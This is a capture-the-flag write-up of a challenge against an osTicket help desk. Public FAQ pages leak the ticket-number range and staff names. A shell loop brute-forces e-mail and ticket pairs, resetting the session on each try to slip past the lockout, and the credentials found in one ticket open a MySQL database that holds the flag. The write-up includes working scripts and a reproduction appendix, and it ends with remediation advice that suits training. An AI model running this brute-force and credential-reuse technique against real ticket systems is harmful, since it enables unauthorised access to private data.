- **Category:** Web / broken access control, information disclosure
- Entry point

`http://ticket.nren.tcc`

- **Root cause:** Ticket access is gated only by an employee e-mail plus a ticket number between 1 and 10 — and the public knowledgebase publishes both halves. A support agent then pasted live database credentials into one of those tickets.
- **Skills:** osTicket enumeration, session-reset brute forcing, credential reuse

<p class="flag"><span>Flag</span><code>FLAG{BZPL-lZ0x-JkZH-gVoD}</code></p>

## The brief

> “We suspect that some of the systems used in our daily operations are allowing sensitive information to leak to competing research organizations. Your task is to determine whether the help desk's ticket management system is secure and no data are in danger.”

The answer is no on both counts, and the two failures are linked. The ticket system lets a stranger read other people's tickets, and one of those tickets contains a production database password. The flag lives behind that password, so the challenge only completes if you walk the whole chain.

## Step 0 — Getting onto the .tcc network

`.tcc` is an internal TLD and resolves only over the event VPN, so the first obstacle is connectivity, not the challenge. As in Chapter 1, I raised the tunnel inside a container rather than on the host. There was no OpenVPN client installed, and the host already had an unrelated WireGuard tunnel up whose routes would have collided with the pushed `10.100.0.0/16`. Keeping the tunnel in a container isolates that entirely.

```
docker run -d --name tcc --cap-add=NET_ADMIN --device /dev/net/tun \
    --dns 1.1.1.1 alpine:latest sleep infinity
docker cp ctfd_ovpn.ovpn tcc:/work/ctfd_ovpn.ovpn
docker exec tcc sh -c 'apk add --no-cache openvpn curl nmap mysql-client'
docker exec tcc sh -c 'openvpn --config /work/ctfd_ovpn.ovpn --daemon --log /tmp/vpn.log'
# OpenVPN does not apply the pushed resolver by itself without an up-script:
docker exec tcc sh -c "grep -oE 'dhcp-option DNS [0-9.]+' /tmp/vpn.log \
    | awk '{print \$3}' | sed 's/^/nameserver /' > /etc/resolv.conf"
$ docker exec tcc nslookup ticket.nren.tcc
Name:   ticket.nren.tcc
Address: 10.99.26.32
```

## Step 1 — Fingerprint the portal

One request identifies the stack and the product:

```
$ curl -s -i http://ticket.nren.tcc/
HTTP/1.1 200 OK
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.4.22
Set-Cookie: OSTSESSID=...; Max-Age=1440; path=/; domain=ticket.nren.tcc; HttpOnly
...
<title>TCC NREN HD</title>      ...      powered by osTicket
```

It is osTicket. The landing page states the rule that defines the whole key space:

> “Every support request is assigned a unique ticket number which you can use to track the progress and responses online. A valid @nren.tcc email address is required to submit or check a ticket.”

Three doors are visible to an anonymous visitor: Knowledgebase, Open a New Ticket and Check Ticket Status. `open.php` turns out to require an account, so it is a dead end. That leaves the knowledgebase and the status form, and the knowledgebase is what makes the status form attackable.

## Step 2 — The knowledgebase publishes the attack parameters

The FAQ tree is public and tiny: three categories, four articles.

```
$ curl -s http://ticket.nren.tcc/kb/index.php | grep -oE 'href="faq\.php\?cid=[0-9]+"'
faq.php?cid=1     # General IT / HelpDesk
faq.php?cid=4     # General IT
faq.php?cid=5     # General IT / Purchase
# articles: faq.php?id=1,2 (HelpDesk) and faq.php?id=4,5 (Purchase)
```

Two of the four articles hand over everything needed.

faq.php?id=2 — “How to check a ticket status?”

> “The quickest way is to use the green button ‘Check Ticket Status’. Fill in your email address (name@nren.tcc format) and your ticket number (should be a number between 1 – 10).”

That single sentence collapses the problem. The ticket number is not a secret token, it is a counter with ten possible values, and the e-mail is a bare first name on a known domain.

faq.php?id=4 and id=5 — the Purchase FAQs

These supply the other half, the names, in passing:

> “If you break more than one PC within a 2-year period (looking at you Dmitri), you will have to pay the repair costs.” “IT does not provide nor manage phones. Eve is responsible for small purchases, so ask her.”

So: `dmitri@nren.tcc` and `eve@nren.tcc`, each against ten numbers. Twenty guesses.

## Step 3 — The form, and what the official hint means

`view.php` renders a form that posts to `login.php` with three fields:

```
$ curl -s http://ticket.nren.tcc/view.php | sed -n '/<form/,/<\/form>/p'
<form action="login.php" method="post" id="clientLogin">
    <input type="hidden" name="__CSRFToken__" value="47583fbe44a0d3..." />
    <input id="email"    type="text" name="lemail"  ... >
    <input id="ticketno" type="text" name="lticket" ... >
    <input class="btn" type="submit" value="View Ticket">
</form>
```

The responses are cleanly separable, which matters more than it sounds:

`Outcome Status Body`

Correct pair 13 bytes (redirect stub)

```
302 → tickets.php
```

Wrong pair form re-rendered with “Access denied”

```
200
```

The challenge ships an official hint: “If guessing does not work, cleaning cache or new browser session might help.” That is a pointer at osTicket's failed-attempt throttle. The counter is kept in the client session, so it is defeated by not reusing the session: request `view.php` again before every single guess, take the fresh `OSTSESSID` and the fresh CSRF token with it, and the counter never climbs above one.

```
#!/bin/sh
# One fresh session per attempt -> the per-session lockout never trips.
# Success is detected POSITIVELY, on HTTP 302 (see "What did not work").
for name in $NAMES; do
  for n in $(seq 1 10); do
    J=$(mktemp)
    T=$(curl -s -c "$J" http://ticket.nren.tcc/view.php \
        | grep -oE 'value="[a-f0-9]{40}"' | grep -oE '[a-f0-9]{40}' | head -1)
    CODE=$(curl -s -b "$J" -c "$J" -o /dev/null -w '%{http_code}' \
        -X POST http://ticket.nren.tcc/login.php \
        --data-urlencode "__CSRFToken__=$T" \
        --data-urlencode "lemail=${name}@nren.tcc" \
        --data-urlencode "lticket=$n" \
        --data-urlencode "submit=View Ticket")
    [ "$CODE" = "302" ] && { echo "HIT ${name}@nren.tcc / ticket $n"; cp "$J"
sess_${name}_${n}.txt; }
    rm -f "$J"
  done
done
```

## Step 4 — Three tickets fall out

```
HIT eve@nren.tcc    / ticket 2
HIT dmitri@nren.tcc / ticket 3
HIT dmitri@nren.tcc / ticket 4
```

With the saved cookie jar, `tickets.php` renders the full thread:

```
curl -s -b sess_dmitri_3.txt -L http://ticket.nren.tcc/tickets.php
```

`# Owner Subject What it exposes`

2 Eve Computer not starting Internal chatter; names a third employee (Jane)

3 Dmitri New database Live database credentials

4 Dmitri Stolen laptop Personnel detail: prior damaged hardware, unlocked car, cost recovery

## Step 5 — The leak itself

Ticket #3 is a request for a test database. The agent, “Kevin IT”, answers by pasting the credentials straight into the thread and closing the ticket as Resolved:

```
Dmitri posted 06/03/26 12:01:17
    Hey, I am building a new CRM software and need a mysql database for tests.
    Give me as many resources as you can [...]
Kevin IT posted 06/03/26 12:11:06
    I will not assign you any special resources, our DB server is reaching its limit.
    database server: db.nren.tcc
    database:        crmtest
    user:            crmtest
    pass:            LearnHowToOptimize
    Closed by Kevin IT with status of Resolved
```

This is the finding the brief asks about. A secret that protects a live service is sitting in a support thread whose entire access control is “know a colleague's first name, and count to ten”.

## Step 6 — The credentials work, and the flag is behind them

The host named in the ticket resolves on the same subnet and answers on MySQL:

```
$ nmap -Pn -n --open -p 1-1000,3306 10.99.26.33
Host is up (0.27s latency).
3306/tcp open  mysql
```

The credentials are accepted from any VPN client. The account is `crmtest@%`, not restricted to an application host:

```
$ mysql -h db.nren.tcc -u crmtest -pLearnHowToOptimize \
    -e "SELECT VERSION(), CURRENT_USER(); SHOW DATABASES; SHOW GRANTS;"
VERSION()                  CURRENT_USER()
12.3.2-MariaDB-ubu2404     crmtest@%
Database
crmtest
information_schema
Grants for crmtest@%
GRANT USAGE ON *.* TO `crmtest`@`%` IDENTIFIED BY PASSWORD '*8A95CC7E1204...'
GRANT SELECT ON `crmtest`.* TO `crmtest`@`%`
```

The privileges are actually scoped sensibly: read-only, one schema. It does not help, because the flag is in that schema:

```
$ mysql -h db.nren.tcc -u crmtest -pLearnHowToOptimize \
    -e "USE crmtest; SHOW TABLES; SELECT * FROM secrets;"
Tables_in_crmtest
secrets
id   type   secret
1    flag   FLAG{BZPL-lZ0x-JkZH-gVoD}
```

The flag mixes glyphs that are easy to transcribe wrongly, so it is worth dumping byte by byte before pasting it into the scoreboard:

```
$ mysql ... -N -B -e 'SELECT secret FROM crmtest.secrets' | od -c
0000000   F   L   A   G   {   B   Z   P   L   -   l   Z   0   x   -   J
0000020   k   Z   H   -   g   V   o   D   }  \n
```

Group two is lower-case L, upper-case Z, digit zero, lower-case x.

## What did not work — and why it is worth writing down

There is no IDOR on the ticket view `tickets.php?id=N` looks like the obvious shortcut, and every value returns 200 with an identical 12 793-byte body. That is not eight readable tickets, it is the same ticket eight times. Checking which ticket actually came back kills the idea:

```
$ for i in 1 2 5 10; do printf "id=%s => " $i; \
    curl -s -b sess_dmitri_4.txt "http://ticket.nren.tcc/tickets.php?id=$i" \
    | grep -oE '#[0-9]+' | head -1; done
id=1 => #4      id=2 => #4      id=5 => #4      id=10 => #4
```

osTicket serves the ticket bound to the session and ignores the parameter. Equal response sizes are a reason to look closer, not a finding.

There is no user-enumeration oracle

If a valid e-mail with the wrong number answered differently from a nonexistent e-mail, names could be enumerated with one request each instead of ten. It does not. Controlling for length — the submitted address is echoed back into the form value, which alone explains the first apparent difference — the bodies are byte-identical, and the timing gap is noise over a VPN:

```
eve@nren.tcc / 9  (valid user, wrong ticket)   5274 bytes   0.815 - 0.830 s
abc@nren.tcc / 9  (no such user)               5274 bytes   0.805 - 0.811 s
```

osTicket's AJAX surface is also closed to anonymous callers: `ajax.php/users?q=` and friends return `400 URL not supported`, `ajax.php/form/*` returns 403, and `scp/ajax.php/users?q=` returns Access Denied.

A negative detector produced a false positive

The first sweep classified a guess as successful when the response did not contain “Access denied”. It reported `jim@nren.tcc / ticket 8`. Re-testing the pair returned a plain “Access denied”: the hit was never real. Any transient error page, throttle page or truncated response satisfies a negative test, which is exactly the class of page a brute-force loop generates.

The fix is to key on the positive signal instead — HTTP 302 — and to re-validate it against known-good pairs before trusting a sweep:

```
eve/2    -> http=302      abc/2  -> http=200
dmitri/3 -> http=302      jim/8  -> http=200
```

A matching control is worth running during a long sweep as well: if a known-good pair stops authenticating, the run has been throttled and every later negative is meaningless.

Six tickets were never attributed

Tickets 1, 5, 6, 7, 9 and 10 exist within the advertised range but were not opened. Roughly seventy common first names (including jane and kevin, both named inside the readable tickets) produced no further 302. They are not needed for the flag, and the three tickets already read are more than enough to answer the brief. But the exposure should be assumed to cover all ten.

## Why this works — and the lesson

Three independent decisions had to line up for an anonymous visitor on the VPN to reach a production password:

The knowledgebase published the key space. “Your ticket number should be a number between 1 – 10” converts an identifier into a ten-value counter, and the Purchase FAQs name staff in passing.

Help text is attack surface. It is written for users, indexed for everyone, and it ages into a disclosure long after the author has moved on.

Possession of a ticket number was treated as authentication. osTicket's e-mail-plus-number form is a convenience for customers without accounts, and it is only as strong as the number. Sequential ticket numbers are an identifier, never a credential. osTicket itself supports a randomised ticket-number format; it was not used.

A secret was pasted into a support thread. Even with the first two fixed, the credential would still be sitting in a ticket, in the database behind the ticket system, in whatever backups and notification e-mails that system generated. Closing a ticket does not unsay it.

The throttle that was supposed to make guessing expensive failed quietly because it counted in the session. Rate limiting bound to a token the attacker controls is not rate limiting. It cost exactly one extra HTTP request per guess.

## Remediation, shortest path first

Rotate the `crmtest` password now, and treat it as public. The ticket is closed; the secret is not. Switch ticket numbers to the random format, so a ticket number is unguessable rather than countable. Bind failed-attempt throttling to source address and target account, not to the session cookie. Remove the number range and the staff names from public FAQ articles. Give agents somewhere to put credentials — a vault with a rotation path and a share link — so pasting them into a thread stops being the convenient option. The read-only, single-schema grant on the account shows the instinct is already there; the delivery channel is what failed.

## Appendix — reproduce from a clean machine

```
# 0. tunnel
docker run -d --name tcc --cap-add=NET_ADMIN --device /dev/net/tun \
    --dns 1.1.1.1 alpine:latest sleep infinity
docker cp ctfd_ovpn.ovpn tcc:/work/ctfd_ovpn.ovpn
docker exec tcc sh -c 'apk add --no-cache openvpn curl nmap mysql-client grep'
docker exec tcc sh -c 'openvpn --config /work/ctfd_ovpn.ovpn --daemon \
                       --log /tmp/vpn.log; sleep 8'
docker exec tcc sh -c "grep -oE 'dhcp-option DNS [0-9.]+' /tmp/vpn.log \
    | awk '{print \$3}' | sed 's/^/nameserver /' > /etc/resolv.conf"
# 1. read the two FAQs that leak the key space and the names
docker exec tcc sh -c 'for i in 2 4 5; do \
    curl -s "http://ticket.nren.tcc/kb/faq.php?id=$i" \
    | sed "s/<[^>]*>//g" | grep -iE "between|Dmitri|Eve"; done'
# 2. guess the pair, one fresh session per attempt, detect on 302
docker exec tcc sh -c 'for nm in dmitri eve; do for n in $(seq 1 10); do
  J=/tmp/j; rm -f $J
  T=$(curl -s -c $J http://ticket.nren.tcc/view.php \
      | grep -oE "value=\"[a-f0-9]{40}\"" | grep -oE "[a-f0-9]{40}" | head -1)
  C=$(curl -s -b $J -c $J -o /dev/null -w "%{http_code}" \
      -X POST http://ticket.nren.tcc/login.php \
      --data-urlencode "__CSRFToken__=$T" --data-urlencode "lemail=$nm@nren.tcc" \
      --data-urlencode "lticket=$n" --data-urlencode "submit=View Ticket")
  [ "$C" = "302" ] && { echo "HIT $nm/$n"; cp $J /tmp/s_${nm}_$n; }
done; done'
# 3. read ticket 3 and lift the credentials
docker exec tcc sh -c 'curl -s -b /tmp/s_dmitri_3 -L http://ticket.nren.tcc/tickets.php \
    | sed "s/<[^>]*>//g" | grep -A4 "database server"'
# 4. flag
docker exec tcc sh -c 'mysql -h db.nren.tcc -u crmtest -pLearnHowToOptimize \
    -N -B -e "SELECT secret FROM crmtest.secrets WHERE type=\"flag\";"'
# FLAG{BZPL-lZ0x-JkZH-gVoD}
```

> Note for Windows / Git Bash: MSYS rewrites arguments that look like Unix paths, so `--device /dev/net/tun` is mangled into a Windows path and `docker run` fails with a usage error. Prefix the command with `MSYS_NO_PATHCONV=1` or write the device as `//dev/net/tun`.
